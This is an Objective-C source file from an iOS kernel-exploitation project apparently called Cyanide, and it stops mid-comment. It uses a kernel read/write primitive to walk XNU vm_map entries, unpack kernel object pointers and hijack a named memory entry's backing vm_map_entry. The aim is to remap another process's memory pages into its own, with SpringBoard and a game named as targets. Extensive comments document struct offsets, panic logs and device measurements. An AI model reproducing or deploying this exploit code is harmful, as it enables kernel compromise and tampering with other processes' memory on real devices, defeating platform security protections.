//
//  vm.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <stdarg.h>
#import <stddef.h>
#import <string.h>
#import "RemoteCall.h"
#import "VM.h"
#import "../../kexploit/krw.h"
#import "../../kexploit/offsets.h"
#import "../../kexploit/kutils.h"
#import "../../kexploit/kexploit_opa334.h"
#import "../../kexploit/terminus_bridge.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

static inline uint32_t vm_kernel_pointer_significant_bits(void) {
    if (terminus_is_active()) {
        return terminus_uses_42bit_va() ? 41U : 38U;
    }
    return 38U;
}

// Size of a "VM map copies" zone element, as reported by the kernel's own
// bound check in the 2026-09-26 10:39 panic: "object ... of size 72".
// That 72-byte object is a struct vm_map_copy, NOT a vm_map_entry. We only
// READ VME_ENTRY_ZONE_BYTES from it (for the DIAG dump). Nothing is written
// into it any more -- see nextAddr below.
#define VME_ENTRY_ZONE_BYTES 0x48u

// offsetof(struct vm_map_copy, c_u.hdr.links.next), i.e. XNU's own
// vm_map_copy_first_entry() macro. The single real backing entry is reached
// through this pointer, not by treating the copy itself as the entry.
#define VME_COPY_FIRST_ENTRY 0x20u

// The only 32-byte block offset that both contains vme_object_or_delta and
// stays inside a 0x48 element: [0x20, 0x40) <= 0x48.
// offsetof() IS legal here: vme_object_or_delta is a plain union member, not a
// bit-field. It measures 0x3c (the union starts at 0x38, after three uint32_t
// ctx bit-fields), so the field ends exactly at 0x40.
#define VME_BLOCK_HI 0x20u

// The one 32-byte block of struct vm_named_entry we can write, and the only
// one that holds .offset. struct vm_named_entry is
//   lck_mtx_t Lock; union{vm_map_t map; vm_map_copy_t copy;} backing;
//   vm_object_offset_t offset; vm_object_size_t size; vm_object_offset_t
//   data_offset; unsigned access:8, protection:4, is_object:1, internal:1,
//   is_sub_map:1, is_copy:1, is_fully_owned:1;
// = 0x38 bytes on xnu-10063 (Lock is 16 B, backing at 0x10 -- the device
// confirms 0x10 in 7/7 samples because that is where backing.copy reads back
// as a live vm_map_copy). So [0x00,0x20) is strictly inside the element and a
// 32-byte store there cannot trip the zone bound check.
#define VNE_BLOCK_BYTES 0x20u

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

// Serialize kwrite_zone_element on vm_map_entry. Concurrent remap from ESP
// bone reads raced XNU's non-sleepable RW lock → kernel panic
// "Taking non-sleepable RW lock with preemption enabled".
static pthread_mutex_t g_vmRemapLock = PTHREAD_MUTEX_INITIALIZER;
static char g_vmLastFail[256] = {0};

const char *vm_last_diag_error(void)
{
    return g_vmLastFail;
}

static void vm_set_diag_fail(const char *fmt, ...)
{
    if (!fmt) return;
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_vmLastFail, sizeof(g_vmLastFail), fmt, ap);
    va_end(ap);
}

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    return vm_map_ptr + off_vm_map_hdr;
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    return kread_ptr(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    return kread_ptr(vm_entry_ptr + off_vm_map_entry_links_next);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    if (!vm_map_ptr || !is_kaddr_valid(vm_map_ptr + off_vm_map_hdr)) return;
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);
    uint64_t numEntries = vm_header_get_nentries(header);
    if (numEntries > 100000) return;

    while (entry != 0 && entry != header && entry != vm_map_ptr &&
           is_kaddr_valid(entry + 0x10) && numEntries > 0) {
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        entry = vm_map_entry_get_next_entry(entry);
        numEntries--;
    }
}

#include <time.h>

static inline uint64_t vm_now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

#define VME_RANGE_CACHE_SLOTS 1024
#define VME_MISS_CACHE_SLOTS  256
#define VME_MISS_TTL_MS       400ULL
typedef struct {
    uint64_t map;
    uint64_t start;
    uint64_t end;
    uint64_t entry;
} VmeRangeCacheSlot;
typedef struct {
    uint64_t map;
    uint64_t pageVA;
    uint64_t failMs;
} VmeMissCacheSlot;
static VmeRangeCacheSlot s_vmeRangeCache[VME_RANGE_CACHE_SLOTS];
static uint32_t s_vmeRangeNext = 0;
static int s_vmeLastHit = 0;
static VmeMissCacheSlot s_vmeMissCache[VME_MISS_CACHE_SLOTS];
static uint32_t s_vmeMissNext = 0;
static pthread_mutex_t s_vmeRangeLock = PTHREAD_MUTEX_INITIALIZER;

void vm_clear_range_cache(void)
{
    pthread_mutex_lock(&s_vmeRangeLock);
    memset(s_vmeRangeCache, 0, sizeof(s_vmeRangeCache));
    s_vmeRangeNext = 0;
    s_vmeLastHit = 0;
    memset(s_vmeMissCache, 0, sizeof(s_vmeMissCache));
    s_vmeMissNext = 0;
    pthread_mutex_unlock(&s_vmeRangeLock);
}

uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    if (!vm_map_ptr || !address) return 0;

    const uint64_t pageVA = address & ~(uint64_t)(PAGE_SIZE - 1);
    const uint64_t nowMs = vm_now_ms();
    uint64_t cachedEntry = 0;
    int cachedSlot = -1;
    bool missHit = false;
    pthread_mutex_lock(&s_vmeRangeLock);
    int hot = s_vmeLastHit;
    if (hot >= 0 && hot < VME_RANGE_CACHE_SLOTS &&
        s_vmeRangeCache[hot].map == vm_map_ptr &&
        s_vmeRangeCache[hot].entry != 0 &&
        address >= s_vmeRangeCache[hot].start &&
        address < s_vmeRangeCache[hot].end) {
        cachedEntry = s_vmeRangeCache[hot].entry;
        cachedSlot = hot;
    } else {
        for (int i = 0; i < VME_RANGE_CACHE_SLOTS; i++) {
            if (s_vmeRangeCache[i].map == vm_map_ptr &&
                s_vmeRangeCache[i].entry != 0 &&
                address >= s_vmeRangeCache[i].start &&
                address < s_vmeRangeCache[i].end) {
                cachedEntry = s_vmeRangeCache[i].entry;
                cachedSlot = i;
                s_vmeLastHit = i;
                break;
            }
        }
    }
    if (!cachedEntry) {
        for (int i = 0; i < VME_MISS_CACHE_SLOTS; i++) {
            if (s_vmeMissCache[i].map == vm_map_ptr &&
                s_vmeMissCache[i].pageVA == pageVA &&
                (nowMs - s_vmeMissCache[i].failMs) < VME_MISS_TTL_MS) {
                missHit = true;
                break;
            }
        }
    }
    pthread_mutex_unlock(&s_vmeRangeLock);

    if (missHit) return 0;

    if (cachedEntry && is_kaddr_valid(cachedEntry)) {
        uint64_t liveStart = 0, liveEnd = 0;
        vm_entry_get_range(cachedEntry, &liveStart, &liveEnd);
        if (liveEnd > liveStart && address >= liveStart && address < liveEnd) {
            pthread_mutex_lock(&s_vmeRangeLock);
            if (cachedSlot >= 0 && s_vmeRangeCache[cachedSlot].entry == cachedEntry) {
                s_vmeRangeCache[cachedSlot].start = liveStart;
                s_vmeRangeCache[cachedSlot].end = liveEnd;
            }
            pthread_mutex_unlock(&s_vmeRangeLock);
            return cachedEntry;
        }
        pthread_mutex_lock(&s_vmeRangeLock);
        if (cachedSlot >= 0 && s_vmeRangeCache[cachedSlot].entry == cachedEntry) {
            s_vmeRangeCache[cachedSlot].entry = 0;
        }
        pthread_mutex_unlock(&s_vmeRangeLock);
    }

    __block uint64_t found_entry = 0;
    __block uint64_t found_start = 0;
    __block uint64_t found_end = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            found_start = start;
            found_end = end;
            *stop = YES;
        }
    });
    if (found_entry && found_end > found_start) {
        pthread_mutex_lock(&s_vmeRangeLock);
        uint32_t slot = s_vmeRangeNext++ % VME_RANGE_CACHE_SLOTS;
        s_vmeRangeCache[slot].map = vm_map_ptr;
        s_vmeRangeCache[slot].start = found_start;
        s_vmeRangeCache[slot].end = found_end;
        s_vmeRangeCache[slot].entry = found_entry;
        s_vmeLastHit = (int)slot;
        pthread_mutex_unlock(&s_vmeRangeLock);
    } else {
        pthread_mutex_lock(&s_vmeRangeLock);
        uint32_t mslot = s_vmeMissNext++ % VME_MISS_CACHE_SLOTS;
        s_vmeMissCache[mslot].map = vm_map_ptr;
        s_vmeMissCache[mslot].pageVA = pageVA;
        s_vmeMissCache[mslot].failMs = nowMs;
        pthread_mutex_unlock(&s_vmeRangeLock);
    }
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= vm_kernel_pointer_significant_bits();
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (terminus_is_active() && ptr) {
        ptr = terminus_canonicalize_ptr(ptr);
    }
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        if (ptr < params->vmpp_base) return 0;
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

// vme_offset is page-denominated. 31cfbe17 changed this to a pass-through
// "byte" interpretation and that was WRONG. The moment 7c0f1f87 made the
// vm_map_copy hijack actually land, the device kernel panicked immediately --
// which is the falsification condition 31cfbe17 itself predicted. A byte offset
// such as 0x1cc000 interpreted as a page number is astronomically out of range,
// and that is what broke vm_page_insert_internal.
//
// Restored to the symmetric pair the author originally had, which is only now
// reachable because nextAddr is the real backing entry:
//     read : bytes = pages << 12
//     write: pages = bytes >> 12
uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

static bool vm_is_v2_submap(uint64_t cand)
{
    if (!is_kaddr_valid(cand)) return false;
    uint64_t hdrW[6] = {0};
    kreadbuf(cand, hdrW, sizeof(hdrW));
    uint64_t first  = terminus_canonicalize_ptr(hdrW[0]);
    uint64_t last   = terminus_canonicalize_ptr(hdrW[1]);
    uint64_t mStart = hdrW[2];
    uint64_t mEnd   = hdrW[3];
    uint32_t nent   = (uint32_t)(hdrW[5] & 0xffffffffULL);

    if (mEnd > mStart && mEnd <= 0x8000000000ULL &&
        (mStart & (PAGE_SIZE - 1)) == 0 && (mEnd & (PAGE_SIZE - 1)) == 0 &&
        nent > 0 && nent <= 0x100000u &&
        is_kaddr_valid(first) && first != cand && is_kaddr_valid(last)) {
        uint64_t fe[4] = {0};
        kreadbuf(first, fe, sizeof(fe));
        if (terminus_canonicalize_ptr(fe[0]) == cand &&
            fe[3] > fe[2] && fe[2] >= mStart && fe[3] <= mEnd &&
            (fe[2] & (PAGE_SIZE - 1)) == 0 && (fe[3] & (PAGE_SIZE - 1)) == 0) {
            return true;
        }
    }
    return false;
}

static void vm_rollback_refcount(uint64_t objAddr, BOOL *bumpedRef)
{
    if (!bumpedRef || !*bumpedRef) return;
    for (int rTry = 0; rTry < 4; rTry++) {
        uint32_t rc = kread32(objAddr + off_vm_object_ref_count);
        if (rc <= 1 || rc > 0x00100001u) break;
        if (kwrite32_expected(objAddr + off_vm_object_ref_count, rc, rc - 1)) break;
    }
    *bumpedRef = NO;
}

static struct VMObject vm_get_object_impl(uint64_t map, uint64_t address, uint64_t knownEntry,
                                          uint64_t expectedStart, uint64_t expectedEnd)
{
    struct VMObject result = {0};

    // knownEntry non-zero means the caller already holds the map entry covering
    // `address`, and that is the entire reason for this split.
    //
    // The base walk in DSMemory.m was calling vm_map_remote_page once per map
    // entry, and vm_map_remote_page resolves an address by walking the whole map
    // to find its entry. So the base walk was quadratic, with every step of both
    // walks going through the socket-based kernel read primitive. That was
    // measured as a watchdog kill: MINHDUC was SIGKILLed on the main thread with
    // the stack vm_get_object -> vm_map_find_entry -> vm_map_iterate_entries ->
    // kreadbuf -> early_kread -> set_target_kaddr -> setsockopt.
    uint64_t entryAddr = knownEntry ? knownEntry : vm_map_find_entry(map, address);
    if (!entryAddr || !is_kaddr_valid(entryAddr) || (entryAddr & 0x7ULL) != 0) {
        if (!knownEntry && map) {
            uint64_t hdr = vm_map_get_header(map);
            uint32_t ne = vm_header_get_nentries(hdr);
            uint64_t e0 = vm_map_header_get_first_entry(hdr);
            uint64_t s0 = 0, e0end = 0;
            if (is_kaddr_valid(e0)) vm_entry_get_range(e0, &s0, &e0end);
            vm_set_diag_fail("find_entry=0 map=0x%llx nent=%u e0=0x%llx [0x%llx..0x%llx)",
                             (unsigned long long)map, ne, (unsigned long long)e0,
                             (unsigned long long)s0, (unsigned long long)e0end);
        } else {
            vm_set_diag_fail("invalid entryAddr=0x%llx", (unsigned long long)entryAddr);
        }
        // Rate limited rather than removed. A miss on an address the game has
        // freed is an expected event at a match boundary -- the caller asked for
        // a page that is genuinely gone -- so this used to print once per read
        // for every pointer the stale object graph still pointed at. Four lines
        // is enough to see that it is happening; the count it used to imply is
        // better read off remaps on the [ESP] status line, which is one line a second
        // instead of
        // one per failed lookup.
        static uint32_t s_noEntryLogged = 0;
        if (s_noEntryLogged < 4) {
            s_noEntryLogged++;
            NSLog(@"[DS] vm_map_find_entry: no entry covers addr=0x%llx "
                  @"(further ones suppressed)",
                  (unsigned long long)address);
        }
        return result;
    }

    if (terminus_vm_entry_uses_64bit_object()) {
        uint64_t ew[8] = {0};
        kreadbuf(entryAddr, ew, sizeof(ew));
        uint64_t start = ew[2];
        uint64_t end   = ew[3];
        if (end <= start || address < start || address >= end) {
            vm_set_diag_fail("v2 entry range [0x%llx..0x%llx) addr=0x%llx",
                             (unsigned long long)start, (unsigned long long)end,
                             (unsigned long long)address);
            return result;
        }
        if (knownEntry && expectedEnd > expectedStart &&
            (start != expectedStart || end != expectedEnd)) {
            vm_set_diag_fail("knownEntry range mismatch");
            return result;
        }
        uint64_t rawObj = ew[5];
        if (rawObj == 0 || (rawObj & 0x3FULL) != 0) {
            vm_set_diag_fail("v2 submap/non-obj raw=0x%llx flags=0x%llx",
                             (unsigned long long)rawObj, (unsigned long long)ew[7]);
            return result;
        }
        uint64_t vmeObject = terminus_canonicalize_ptr(rawObj);
        if (!is_kaddr_valid(vmeObject) || vmeObject < (VM_MIN_KERNEL_ADDRESS + 0x01000000ULL) ||
            (terminus_uses_42bit_va() && vmeObject < 0xfffffe1000000000ULL)) {
            vm_set_diag_fail("v2 bad vmeObj=0x%llx raw=0x%llx",
                             (unsigned long long)vmeObject, (unsigned long long)rawObj);
            return result;
        }
        if (vm_is_v2_submap(vmeObject)) {
            vm_set_diag_fail("v2 reject submap=0x%llx addr=0x%llx",
                             (unsigned long long)vmeObject, (unsigned long long)address);
            return result;
        }
        uint64_t v2ObjSize = kread64(vmeObject + off_vm_object_vo_un1_vou_size);
        if (v2ObjSize < PAGE_SIZE || v2ObjSize > 0x200000000ULL) {
            vm_set_diag_fail("v2 reject implausible obj size=0x%llx obj=0x%llx",
                             (unsigned long long)v2ObjSize, (unsigned long long)vmeObject);
            return result;
        }
        // iOS 27.2 v2 vm_map_entry packs { vme_alias:12, vme_offset:52 } at +0x30
        // (lower 12 bits = VM_MEMORY_* alias tag, upper bits = 4KB-page-aligned byte offset).
        uint64_t objectOffs = ew[6] & ~0xfffULL;
        uint64_t entryOffs  = (address - start) + objectOffs;
        result.vmAddress    = address;
        result.address      = vmeObject;
        result.objectOffset = objectOffs;
        result.entryOffset  = entryOffs;
        return result;
    }

    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, VME_ENTRY_ZONE_BYTES);
    if (entry.links.end <= entry.links.start ||
        address < entry.links.start || address >= entry.links.end) {
        vm_set_diag_fail("entry range [0x%llx..0x%llx) addr=0x%llx",
                         (unsigned long long)entry.links.start,
                         (unsigned long long)entry.links.end,
                         (unsigned long long)address);
        return result;
    }
    if (knownEntry && expectedEnd > expectedStart &&
        (entry.links.start != expectedStart || entry.links.end != expectedEnd)) {
        vm_set_diag_fail("knownEntry range mismatch");
        return result;
    }
    // Reject submap and atomic entries cleanly within the 0x48-byte zone bound:
    // submap entries store a vm_map* / bits instead of a packed vm_object*, and
    // passing a non-object to mach_vm_map panics in XNU.
    if (entry.vme_ctx_is_sub_map || entry.is_sub_map || entry.vme_ctx_atomic) {
        vm_set_diag_fail("submap/atomic sub=%d atomic=%d",
                         (int)entry.is_sub_map, (int)entry.vme_ctx_atomic);
        return result;
    }

    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;

    uint32_t vme_object = entry.vme_object_or_delta;
    if (vme_object == 0) {
        uint32_t dw[8] = {0};
        memcpy(dw, (const uint8_t *)&entry + 0x20, sizeof(dw));
        vm_set_diag_fail("vme_object==0 entry=0x%llx e20=%x.%x.%x.%x.%x.%x.%x.%x",
                         (unsigned long long)entryAddr,
                         dw[0], dw[1], dw[2], dw[3], dw[4], dw[5], dw[6], dw[7]);
        return result;
    }
    uint64_t vmeObject = vm_unpack_pointer((uint64_t)vme_object, &params);
    if (!is_kaddr_valid(vmeObject) ||
        (vmeObject & 0x3FULL) != 0 ||
        vmeObject < (VM_MIN_KERNEL_ADDRESS + 0x01000000ULL)) {
        uint32_t dw[8] = {0};
        memcpy(dw, (const uint8_t *)&entry + 0x20, sizeof(dw));
        vm_set_diag_fail("unpack bad raw32=0x%x vmeObj=0x%llx e20=%x.%x.%x.%x.%x.%x.%x.%x",
                         vme_object, (unsigned long long)vmeObject,
                         dw[0], dw[1], dw[2], dw[3], dw[4], dw[5], dw[6], dw[7]);
        static uint32_t s_badObjLogged = 0;
        if (s_badObjLogged < 4) {
            s_badObjLogged++;
            printf("[DS][%s:%d] invalid VM object 0x%llx for addr=0x%llx "
                   "(raw32=0x%x) -- further ones suppressed\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)vmeObject,
                   (unsigned long long)address,
                   vme_object);
        }
        return result;
    }
 
    uint64_t vme_offset_raw = entry.vme_offset;
    uint64_t objectOffs = VME_OFFSET(vme_offset_raw);
 
    uint64_t entryOffs = address - entry.links.start + objectOffs;
 
    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;
 
    return result;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    return vm_get_object_impl(map, address, 0, 0, 0);
}

// Same answer as vm_get_object(map, address) for an address inside an entry the
// caller already holds, without walking the map to find it a second time.
struct VMObject vm_get_object_from_entry(uint64_t entryAddr, uint64_t address)
{
    struct VMObject empty = {0};
    // is_kaddr_valid rather than E_START, which lives in DSMemory.m: this file
    // does not define it, and the entry is about to be kreadbuf'd whole anyway,
    // so validating the pointer itself is the whole of the check.
    if (!is_kaddr_valid(entryAddr)) return empty;
    return vm_get_object_impl(0, address, entryAddr, 0, 0);
}
 

static struct VMShmem vm_create_shmem_with_object_locked(struct VMObject *object)
{
    struct VMShmem shmem = {0};
    if (!object || !is_kaddr_valid(object->address)) {
        static uint32_t s_noObjAddrLogged = 0;
        if (s_noObjAddrLogged < 4) {
            s_noObjAddrLogged++;
            printf("[DS][%s:%d] invalid VM object 0x%llx -- further ones suppressed\n",
                   __FUNCTION__, __LINE__,
                   object ? (unsigned long long)object->address : 0);
        }
        return shmem;
    }

    // Single-page remap (Cyanide/Fl0rk page cache):
    // named entry is ONE page; vme_offset points at that page in the target
    // object; mach_vm_map uses offset 0. Mapping full-object size + entryOffset
    // caused panic: vm_page_insert_internal offset past object bounds
    // (e.g. off=0x11cc000 into object size=0x4000).
    uint64_t pageObjectOffset = object->entryOffset & ~PAGE_MASK_K;
    uint64_t objectSize = kread64(object->address + off_vm_object_vo_un1_vou_size);
    if (objectSize < PAGE_SIZE || objectSize > 0x200000000ULL ||
        pageObjectOffset >= objectSize ||
        (objectSize - pageObjectOffset) < PAGE_SIZE) {
        vm_set_diag_fail("objSize=0x%llx pageOff=0x%llx obj=0x%llx o10=%llx o20=%llx",
                         (unsigned long long)objectSize, (unsigned long long)pageObjectOffset,
                         (unsigned long long)object->address,
                         (unsigned long long)kread64(object->address + 0x10),
                         (unsigned long long)kread64(object->address + 0x20));
        static uint32_t s_pastSizeLogged = 0;
        if (s_pastSizeLogged < 4) {
            s_pastSizeLogged++;
            printf("[DS][%s:%d] page offset 0x%llx past object size 0x%llx "
                   "addr=0x%llx -- further ones suppressed\n",
                   __FUNCTION__, __LINE__,
                   (unsigned long long)pageObjectOffset,
                   (unsigned long long)objectSize,
                   (unsigned long long)object->vmAddress);
        }
        return shmem;
    }

    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, PAGE_SIZE, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        vm_set_diag_fail("mach_vm_map failed kr=0x%x (%s)", ret, mach_error_string(ret));
        printf("[DS][%s:%d] mach_vm_allocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        return shmem;
    }

    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = PAGE_SIZE;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        vm_set_diag_fail("mach_vm_map failed kr=0x%x (%s)", ret, mach_error_string(ret));
        printf("[DS][%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
        return shmem;
    }

    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        vm_set_diag_fail("namedEntry invalid=0x%llx", (unsigned long long)shmemNamedEntry);
        mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
        if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
        return shmem;
    }
    uint64_t shmemVMCopyAddr = kread_ptr(shmemNamedEntry + off_vm_named_entry_backing_copy);
    if (!is_kaddr_valid(shmemVMCopyAddr)) {
        vm_set_diag_fail("vmCopy invalid=0x%llx ne10=0x%llx ne18=0x%llx",
                         (unsigned long long)shmemVMCopyAddr,
                         (unsigned long long)kread64(shmemNamedEntry + 0x10),
                         (unsigned long long)kread64(shmemNamedEntry + 0x18));
        mach_vm_deallocate(mach_task_self_, localAddr, PAGE_SIZE);
        if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
        return shmem;
    }
    // XNU declares the backing map entry as the FIRST MEMBER BY VALUE:
    //
    //     struct vm_map_copy {
    //         vm_map_entry_t  vmc_entry;    // <- offset 0, this is what we hijack
    //         vm_map_entry_t *vmc_next;
    //         ...
    //     };
    //
    // so the vm_map_entry to patch lives AT the vm_map_copy address.
    //
    // This used to be:
    //     uint64_t nextAddr = kread64(shmemVMCopyAddr + off_vm_named_entry_size);
    // off_vm_named_entry_size is 0x20 and is offsetof(vm_named_entry, size) -- an
    // offset into vm_named_entry, never into vm_map_copy. Applied to a
    // vm_map_copy pointer, 0x20 lands inside vmc_entry itself: struct
    // vm_map_entry in remote/VM.h puts links at 0x00..0x1F (prev/tnext/start/end,
    // 4 x 8) and store at 0x20, so that read returned store.rbe_left, i.e. heap
    // junk, and handed it to kwrite_zone_element.
    //
    // That is why nothing crashed and nothing worked. The hijack landed on an
    // rbe_left field -- a legacy red-black-tree hook that modern XNU does not
    // walk -- so the named entry kept pointing at its own anonymous page. Writes
    // were invisible to the target and reads returned whatever our private page
    // happened to hold. Measured on device 2026-09-26 10:30 (commit eaf46c86):
    // strlen() executed inside SpringBoard returned 0 three times per attempt,
    // and sb_via_bounce came back 0x0 / 0x3 / 0x4233627577576168 ("hAwUb3B").
    // The object at shmemVMCopyAddr is a struct vm_map_copy, NOT a
    // struct vm_map_entry. Its layout, measured with the compiler against
    // Apple open-source tag xnu-10063.121.3 and confirmed byte-for-byte
    // against 7 device samples on 2026-09-26 11:25 (commit ce1d3b38):
    //
    //   +0x00 u16 type          = 0x0001 = VM_MAP_COPY_ENTRY_LIST   [seen]
    //   +0x08 u64 offset                                                 [seen 0]
    //   +0x10 u64 size          = 0x4000, a 16 KB named entry        [seen]
    //   +0x18    c_u.hdr.links.prev   -> first entry (nentries == 1) [varies]
    //   +0x20    c_u.hdr.links.next   -> vm_map_copy_first_entry()  [varies]
    //   +0x28    c_u.hdr.links.start                             [seen 0]
    //   +0x30    c_u.hdr.links.end                               [seen 0]
    //   +0x38 int nentries      = 1                                  [seen 1]
    //   +0x3c u16 page_shift    = 0x000e -> 1 << 14 == 0x4000        [seen]
    //   +0x40    c_u.hdr.rb_head_store = 0xBAADC0D1 = SKIP_RB_TREE   [seen]
    //
    // 0xBAADC0D1 is a named XNU constant (osfmk/vm/vm_map_store.h:126),
    // not allocator poison. Seeing it pinned at +0x40 is what identified the
    // whole object as a vm_map_copy.
    //
    // The 7 device samples also proved 0x3c is a CONSTANT 0x0001000e across
    // every entry while +0x18/+0x20 changed per entry, i.e. we were writing
    // 4 bytes into cpy_hdr.page_shift -- a live header field -- and calling
    // it MATCH. Hence strlen() kept returning 0 with no crash.
    //
    // The entry to patch is therefore the one the copy points at:
    //     nextAddr = kread64(shmemVMCopyAddr + 0x20)
    // which is XNU's own vm_map_copy_first_entry() macro. offsetof(entry,
    // vme_object_or_delta) stays 0x3c, but it is now applied to the entry
    // and no longer to the copy.
    const bool isV2 = terminus_vm_entry_uses_64bit_object();
    const uint32_t copyFirstOff = isV2 ? 0x00u : VME_COPY_FIRST_ENTRY;
    const uint32_t copySizeOff  = isV2 ? 0x20u : 0x10u;
    const uint32_t copyNentOff  = isV2 ? 0x28u : 0x38u;

    uint64_t nextAddr = kread_ptr(shmemVMCopyAddr + copyFirstOff);
    uint32_t copyNentries = kread32(shmemVMCopyAddr + copyNentOff);
    if (!is_kaddr_valid(nextAddr) || copyNentries != 1) {
        vm_set_diag_fail("vm_map_copy first_entry=0x%llx nent=%u v2=%d c00=%llx c20=%llx c28=%llx",
                         (unsigned long long)nextAddr, copyNentries, (int)isV2,
                         (unsigned long long)kread64(shmemVMCopyAddr + 0x00),
                         (unsigned long long)kread64(shmemVMCopyAddr + 0x20),
                         (unsigned long long)kread64(shmemVMCopyAddr + 0x28));
        printf("[DS][%s:%d] vm_map_copy invalid first_entry=0x%llx nentries=%u\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr, copyNentries);
        mach_vm_deallocate(mach_task_self(), localAddr, PAGE_SIZE);
        if (MACH_PORT_VALID(memoryObject)) mach_port_deallocate(mach_task_self_, memoryObject);
        return shmem;
    }

    // -------------------------------------------------------------------------
    // The 0x48-byte "VM map copies" element is the vm_map_copy at
    // shmemVMCopyAddr; nextAddr is the separate vm_map_entry it points at.
    // The historical panic quoted below is why writes are limited to one
    // 32-byte block, and it is still the right bound to respect.
    //
    // Proof from the device (panic 2026-09-26 10:39, incident B668A9A9,
    // xnu-10063.122.3 on iPhone13,2 / 21F90):
    //
    //   panic(cpu 5 caller 0xfffffff02745c7b0): zone bound checks:
    //   buffer 0xffffffdf028a8910 of length 32 overflows object
    //   0xffffffdf028a88e0 of size 72 in zone 0xfffffff029304640[VM map copies]
    //
    //   0x8910 - 0x88e0 = 0x30, and 0x30 + 0x20 = 0x50 > 0x48  (overrun by 8)
    //
    // That is exactly kwrite_zone_element's third chunk for len == 80:
    //   chunk 1  dst + 0x00   (32B)
    //   chunk 2  dst + 0x20   (32B)
    //   chunk 3  remaining 16 -> adjust 16 -> writeDst = 64 - 16 = dst + 0x30
    //
    // and sizeof(struct vm_map_entry) is 80 (0x50): links 32 + store 24 +
    // union 8 + vme_alias/vme_offset 8 + bitfield 4 + counts 4.
    //
    // So the premise in the old comment here -- "vmc_entry is the FIRST MEMBER
    // BY VALUE, so the vm_map_entry to patch lives AT the vm_map_copy address"
    // -- is arithmetically impossible: an 80-byte entry cannot be a member of
    // a 72-byte element. Writing sizeof(struct vm_map_entry) bytes is the bug.
